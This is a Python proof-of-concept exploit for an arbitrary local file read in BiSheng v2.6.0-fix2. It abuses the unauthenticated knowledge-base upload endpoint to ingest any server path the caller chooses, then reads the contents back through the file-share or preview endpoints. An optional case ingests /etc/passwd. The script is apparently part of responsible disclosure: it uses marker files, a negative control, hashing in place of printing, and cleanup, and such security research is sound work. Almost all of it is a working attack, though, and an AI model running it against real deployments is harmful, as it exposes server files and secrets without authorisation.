#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 file_download local path traversal allows arbitrary file read (CWE-22, CVSS 6.5)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import hashlib
import json
import os
import secrets
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
TARGET = os.environ.get("BISHENG_TARGET_PATH", "/tmp/bisheng_lfi_marker.txt")
TOKEN = os.environ.get("BISHENG_SESSION_TOKEN", "")
KB_ID = os.environ.get("BISHENG_KB_ID", "")
ANON_KB = os.environ.get("BISHENG_ANON_KB_ID", "")
MODEL_ID = os.environ.get("BISHENG_EMBED_MODEL_ID", "")
EXPECTED = os.environ.get("BISHENG_EXPECTED_MARKER", "")
BIN_PATH = os.environ.get("BISHENG_BIN_PATH", "")
TEST_PASSWD = os.environ.get("BISHENG_TEST_PASSWD", "") == "1"
MINIO_BASE = os.environ.get("BISHENG_MINIO_BASE", "http://127.0.0.1:3001").rstrip("/")
TAG = secrets.token_hex(4)

created_kbs = []
created_files = []


def request(method, path, payload=None, form=None, with_auth=False):
    data = None
    headers = {}
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    elif form is not None:
        data = urllib.parse.urlencode(form).encode("utf-8")
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if with_auth and TOKEN:
        headers["Authorization"] = "Bearer " + TOKEN
        headers["Cookie"] = "access_token_cookie=" + TOKEN
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode("utf-8")


def fetch(url):
    req = urllib.request.Request(url, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode("utf-8")


def parse(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}


def show(label, status, raw, limit=400):
    print("[*] %s -> HTTP %s" % (label, status))
    print("    " + raw.decode("utf-8", "replace")[:limit].replace("\n", " "))


def create_kb(name):
    if MODEL_ID:
        status, raw = request("POST", "/api/v2/filelib/",
                              payload={"name": name, "type": 0, "model": int(MODEL_ID)})
    else:
        status, raw = request("POST", "/api/v2/filelib/",
                              payload={"name": name, "type": 3})
    show("anonymous v2 create " + name, status, raw)
    body = parse(raw)
    kb_id = body.get("kb_id") or (body.get("data") or {}).get("id")
    if kb_id:
        created_kbs.append(kb_id)
    return kb_id


def upload_path(kb_id, local_path):
    status, raw = request("POST", "/api/v2/filelib/file/%s" % kb_id,
                          form={"file_url": local_path})
    show("anonymous upload of " + local_path, status, raw)
    data = parse(raw).get("data") or {}
    file_id = data.get("id") if isinstance(data, dict) else None
    if file_id:
        created_files.append(file_id)
    return file_id, data


def share_readback(file_id):
    # GET /api/v1/knowledge/file_share -> presigned original_url -> bytes.
    if not (TOKEN and file_id):
        print("[*] share readback skipped: needs BISHENG_SESSION_TOKEN and a file id")
        return None
    status, raw = request("GET", "/api/v1/knowledge/file_share?file_id="
                          + urllib.parse.quote(str(file_id)), with_auth=True)
    body = parse(raw)
    url = (body.get("data") or {}).get("original_url") if isinstance(body, dict) else None
    print("[*] file_share(file_id=%s) -> HTTP %s" % (file_id, status))
    print("    original_url: " + str(url)[:160])
    if not url:
        return None
    if not url.startswith("http"):
        url = MINIO_BASE + url
    status, data = fetch(url)
    if status != 200:
        print("    download -> HTTP %s" % status)
        return None
    print("    downloaded %d bytes, sha256 %s"
          % (len(data), hashlib.sha256(data).hexdigest()))
    return data


print("[*] server-side target path: " + TARGET)
print("[*] create a benign marker on the server first, for example:")
print("    docker exec bisheng-backend sh -c 'printf BISHENG_MARKER_demo > %s'" % TARGET)

# Case A: unauthenticated ingestion of an arbitrary local path, then an
# authenticated share/download readback of the stored object.
if ANON_KB:
    anon_kb = ANON_KB
    print("[*] A0 caller-supplied knowledge resource %s; it will not be deleted" % ANON_KB)
else:
    anon_kb = create_kb("lfi" + TAG)

if anon_kb:
    file_id, data = upload_path(anon_kb, TARGET)
    print("    A2 file_id=%s object_name=%s"
          % (file_id, data.get("object_name") if isinstance(data, dict) else None))
    payload = share_readback(file_id)
    if payload is not None:
        print("    A4 readback: " + payload.decode("utf-8", "replace")[:200])
        if EXPECTED:
            print("    A4 marker match: %s" % (EXPECTED.encode("utf-8") in payload))

    missing = TARGET + ".does_not_exist"
    status, raw = request("POST", "/api/v2/filelib/file/%s" % anon_kb,
                          form={"file_url": missing})
    show("A3 negative control (nonexistent path)", status, raw)

# Case B: authenticated readback through the knowledge preview endpoint.
if TOKEN and KB_ID:
    status, raw = request("POST", "/api/v1/knowledge/preview",
                          payload={"knowledge_id": int(KB_ID),
                                   "file_list": [{"file_path": TARGET}],
                                   "cache": False},
                          with_auth=True)
    show("B1 authenticated preview submit", status, raw)
    preview_id = (parse(raw).get("data") or {}).get("preview_file_id")
    for _ in range(30):
        if not preview_id:
            break
        time.sleep(2)
        status, raw = request("GET", "/api/v1/knowledge/preview/status?preview_file_id="
                              + urllib.parse.quote(str(preview_id)), with_auth=True)
        state = (parse(raw).get("data") or {})
        if state.get("status") in ("completed", "error"):
            inner = state.get("data") or {}
            chunks = inner.get("chunks") or []
            print("[*] B2 preview status: %s, chunks: %d"
                  % (state.get("status"), len(chunks)))
            text = "".join(c.get("text", "") for c in chunks if isinstance(c, dict))
            print("    readback: " + text[:200])
            if EXPECTED:
                print("    marker match: %s" % (EXPECTED in text))
            break
else:
    print("[*] B skipped: set BISHENG_SESSION_TOKEN and BISHENG_KB_ID for the readback case")

# Case C: a non-whitelisted extension (.bin) is ingested and read back byte-exact.
if BIN_PATH:
    bin_kb = create_kb("lfi" + TAG + "bin")
    if bin_kb:
        file_id, data = upload_path(bin_kb, BIN_PATH)
        print("    C1 file_id=%s object_name=%s"
              % (file_id, data.get("object_name") if isinstance(data, dict) else None))
        payload = share_readback(file_id)
        if payload is not None:
            print("    C2 readback: " + payload.decode("utf-8", "replace")[:120])
else:
    print("[*] C skipped: set BISHENG_BIN_PATH to a non-whitelisted marker on the server")

# Case D: /etc/passwd is accepted and stored (metadata only; bytes hashed, not printed).
if TEST_PASSWD:
    passwd_kb = create_kb("lfi" + TAG + "passwd")
    if passwd_kb:
        file_id, data = upload_path(passwd_kb, "/etc/passwd")
        print("    D1 file_id=%s object_name=%s"
              % (file_id, data.get("object_name") if isinstance(data, dict) else None))
        payload = share_readback(file_id)
        if payload is not None:
            print("    D2 stored %d bytes, sha256 %s (contents not printed)"
                  % (len(payload), hashlib.sha256(payload).hexdigest()))
else:
    print("[*] D skipped: set BISHENG_TEST_PASSWD=1 to ingest /etc/passwd")

# Cleanup: remove only the files and knowledge resources this script created.
print("[*] cleanup")
for file_id in created_files:
    request("DELETE", "/api/v2/filelib/file/%s" % file_id)
for kb_id in created_kbs:
    request("DELETE", "/api/v2/filelib/%s" % kb_id)
print("    deleted script-created files: %s" % (created_files or "none"))
print("    deleted script-created knowledge resources: %s" % (created_kbs or "none"))
if ANON_KB:
    print("    caller-supplied knowledge resource %s was left untouched" % ANON_KB)
